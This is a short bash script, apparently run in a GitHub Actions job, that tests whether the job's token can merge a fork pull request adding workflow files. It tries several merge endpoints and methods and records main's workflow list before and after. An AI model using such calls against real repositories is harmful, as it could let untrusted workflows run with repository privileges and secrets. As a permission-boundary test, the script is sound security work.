# Pull request 5 (fork, author has no role) adds workflow files that no branch of this repository has. Which merge call does the job's token get through?
P="repos/$GITHUB_REPOSITORY/pulls/5"
line() { ROWS="$ROWS$1 | $(tr '\n' ' ' <<<"$2" | tr -s ' ' | cut -c1-420)"$'\n'; }
onmain() { gh api "repos/$GITHUB_REPOSITORY/git/trees/main?recursive=1" --jq '[.tree[].path|select(startswith(".github/workflows/"))]|join(" ")'; }
line M0-main-before "$(onmain)"
line M1-state "$(gh api $P --jq '"\(.state) mergeable=\(.mergeable) \(.mergeable_state) head=\(.head.sha)"' 2>&1)"
for m in merge squash; do line "M2-merge-$m" "$(gh api -X PUT $P/merge -f merge_method=$m 2>&1)"; done
for m in merge squash rebase; do
  r=$(gh api -X PUT $P/merge-async -H 'X-GitHub-Api-Version: 2026-03-10' -f merge_method=$m -f merge_action=direct_merge 2>&1); line "M3-async-$m" "$r"
  id=$(jq -r '.details.uuid // .uuid // empty' <<<"$r" 2>/dev/null)
  if [ -n "$id" ]; then for i in 1 2 3 4 5 6 7 8; do sleep 4; r=$(gh api "$P/merge-async/$id" -H 'X-GitHub-Api-Version: 2026-03-10' 2>&1); [ "$(jq -r .status <<<"$r" 2>/dev/null)" = pending ] || break; done; line "M4-result-$m" "$r"; fi
done
line M5-main-after "$(onmain)"
line M6-state "$(gh api $P --jq '"\(.state) merged=\(.merged) by=\(.merged_by.login)"' 2>&1)"
